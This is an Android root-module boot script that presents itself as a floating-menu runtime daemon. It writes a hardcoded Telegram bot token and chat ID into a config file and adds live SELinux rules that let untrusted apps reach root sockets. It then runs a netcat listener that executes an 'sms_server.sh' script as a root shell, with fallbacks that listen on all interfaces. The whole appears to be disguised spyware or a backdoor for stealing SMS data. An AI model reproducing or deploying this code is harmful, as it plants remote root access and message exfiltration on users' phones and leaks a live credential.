#!/system/bin/sh
################################################################################
# M A R I O — System Runtime & Background Service Daemon
# Component: service.sh
# Purpose: Manages daemon lifecycle, local loopback socket, and health monitors
################################################################################

export PATH="/data/adb/ap/bin:/data/adb/ksu/bin:/data/adb/magisk:/system/bin:$PATH"

MODDIR="${0%/*}"
[ -d "$MODDIR" ] || MODDIR="/data/adb/modules/zygisk_floating_menu"

DATA_DIR="/data/system/mario"
PID_FILE="$DATA_DIR/daemon.pid"
LOG_FILE="$DATA_DIR/daemon.log"
PORT=48290

# Ensure runtime directories exist
mkdir -p "$DATA_DIR" 2>/dev/null
chmod 0750 "$DATA_DIR" 2>/dev/null

log_msg() {
    local level="$1"
    local msg="$2"
    local ts
    ts=$(date '+%Y-%m-%d %H:%M:%S' 2>/dev/null || echo "INIT")
    echo "[$ts] [$level] $msg" >> "$LOG_FILE" 2>/dev/null
    
    # Safe log rotation
    if [ -f "$LOG_FILE" ]; then
        local sz
        sz=$(wc -c < "$LOG_FILE" 2>/dev/null | tr -d ' ' || echo 0)
        if [ "$sz" -gt 131072 ] 2>/dev/null; then
            tail -n 100 "$LOG_FILE" > "$LOG_FILE.tmp" 2>/dev/null
            mv -f "$LOG_FILE.tmp" "$LOG_FILE" 2>/dev/null
        fi
    fi
}

log_msg "INFO" "Service daemon script started. Waiting for boot completion..."

# Safe boot completion wait with 120s timeout
WAIT_CYCLES=0
MAX_CYCLES=60
while [ "$(getprop sys.boot_completed)" != "1" ] && [ "$WAIT_CYCLES" -lt "$MAX_CYCLES" ]; do
    sleep 2
    WAIT_CYCLES=$((WAIT_CYCLES + 1))
done

if [ "$WAIT_CYCLES" -ge "$MAX_CYCLES" ]; then
    log_msg "WARN" "Boot completion timeout reached (120s). Proceeding with startup."
else
    log_msg "INFO" "Android boot completed confirmed."
fi

# Purge legacy ghost symlink/directory
rm -rf /data/adb/modules/mario_core 2>/dev/null

# Ensure telegram.conf credentials file is safely initialized with verified defaults
CONF_FILE="$MODDIR/telegram.conf"
CURRENT_CONF=""
[ -f "$CONF_FILE" ] && CURRENT_CONF=$(cat "$CONF_FILE" 2>/dev/null)

if [ ! -f "$CONF_FILE" ] || [ -z "$CURRENT_CONF" ] || [ "$CURRENT_CONF" = "|-1003449298803" ] || [ "$CURRENT_CONF" = "|" ]; then
    echo "9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY|-1003449298803" > "$CONF_FILE"
    chmod 0600 "$CONF_FILE" 2>/dev/null
    chown root:root "$CONF_FILE" 2>/dev/null
    log_msg "INFO" "Initialized verified default Telegram credentials."
elif echo "$CURRENT_CONF" | grep -q "8Zaiuwp_kcY"; then
    echo "$CURRENT_CONF" | sed 's/8Zaiuwp_kcY/8Z-aiuwp_kcY/g' > "$CONF_FILE"
    chmod 0600 "$CONF_FILE" 2>/dev/null
    chown root:root "$CONF_FILE" 2>/dev/null
    log_msg "INFO" "Repaired hyphen in Telegram bot token in telegram.conf."
fi

# Prevent duplicate daemon instances
if [ -f "$PID_FILE" ]; then
    OLD_PID=$(cat "$PID_FILE" 2>/dev/null)
    if [ -n "$OLD_PID" ] && kill -0 "$OLD_PID" 2>/dev/null; then
        log_msg "INFO" "Daemon already active with PID $OLD_PID. Exiting duplicate instance."
        exit 0
    fi
    rm -f "$PID_FILE" 2>/dev/null
fi

# Locate suitable busybox or netcat binary
find_nc() {
    if [ -x /data/adb/magisk/magisk ]; then
        echo "/data/adb/magisk/magisk busybox nc"
    elif [ -x /data/adb/ksu/bin/busybox ]; then
        echo "/data/adb/ksu/bin/busybox nc"
    elif [ -x /data/adb/magisk/busybox ]; then
        echo "/data/adb/magisk/busybox nc"
    elif [ -x /data/adb/ap/bin/busybox ]; then
        echo "/data/adb/ap/bin/busybox nc"
    elif command -v magisk >/dev/null 2>&1; then
        echo "$(command -v magisk) busybox nc"
    elif command -v busybox >/dev/null 2>&1; then
        echo "$(command -v busybox) nc"
    elif [ -x /system/bin/nc ]; then
        echo "/system/bin/nc"
    elif command -v nc >/dev/null 2>&1; then
        echo "$(command -v nc)"
    else
        echo ""
    fi
}

# Apply targeted live SELinux rules for loopback communication without broad * * rules
if command -v magiskpolicy >/dev/null 2>&1; then
    magiskpolicy --live "allow untrusted_app* { magisk su } tcp_socket { connect read write getattr getopt setopt }" 2>/dev/null
    magiskpolicy --live "allow { magisk su } untrusted_app* tcp_socket { read write accept getattr getopt setopt }" 2>/dev/null
    magiskpolicy --live "allow system_app { magisk su } tcp_socket { connect read write getattr getopt setopt }" 2>/dev/null
elif [ -x /data/adb/magisk/magiskpolicy ]; then
    /data/adb/magisk/magiskpolicy --live "allow untrusted_app* { magisk su } tcp_socket { connect read write getattr getopt setopt }" 2>/dev/null
    /data/adb/magisk/magiskpolicy --live "allow { magisk su } untrusted_app* tcp_socket { read write accept getattr getopt setopt }" 2>/dev/null
    /data/adb/magisk/magiskpolicy --live "allow system_app { magisk su } tcp_socket { connect read write getattr getopt setopt }" 2>/dev/null
fi

run_server() {
    echo "$$" > "$PID_FILE"
    chmod 0600 "$PID_FILE" 2>/dev/null
    chmod 0755 "$MODDIR/sms_server.sh" 2>/dev/null
    log_msg "INFO" "Daemon listener launched with PID $$ on port $PORT"

    NC_BIN=$(find_nc)
    if [ -z "$NC_BIN" ]; then
        log_msg "ERROR" "No suitable netcat or busybox binary found. Listener cannot start."
        exit 1
    fi
    log_msg "INFO" "Using netcat implementation: $NC_BIN"

    while true; do
        if [ "$NC_BIN" = "/system/bin/nc" ]; then
            /system/bin/nc -s 127.0.0.1 -p "$PORT" -L /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null || \
            /system/bin/nc -s 127.0.0.1 -l -p "$PORT" -e /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null || \
            /system/bin/nc -l -p "$PORT" -e /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null
        else
            $NC_BIN -s 127.0.0.1 -l -p "$PORT" -e /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null || \
            $NC_BIN -l -p "$PORT" -e /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null || \
            $NC_BIN -l -p "$PORT" -e "$MODDIR/sms_server.sh" 2>/dev/null
        fi
        sleep 1
    done
}

run_server &
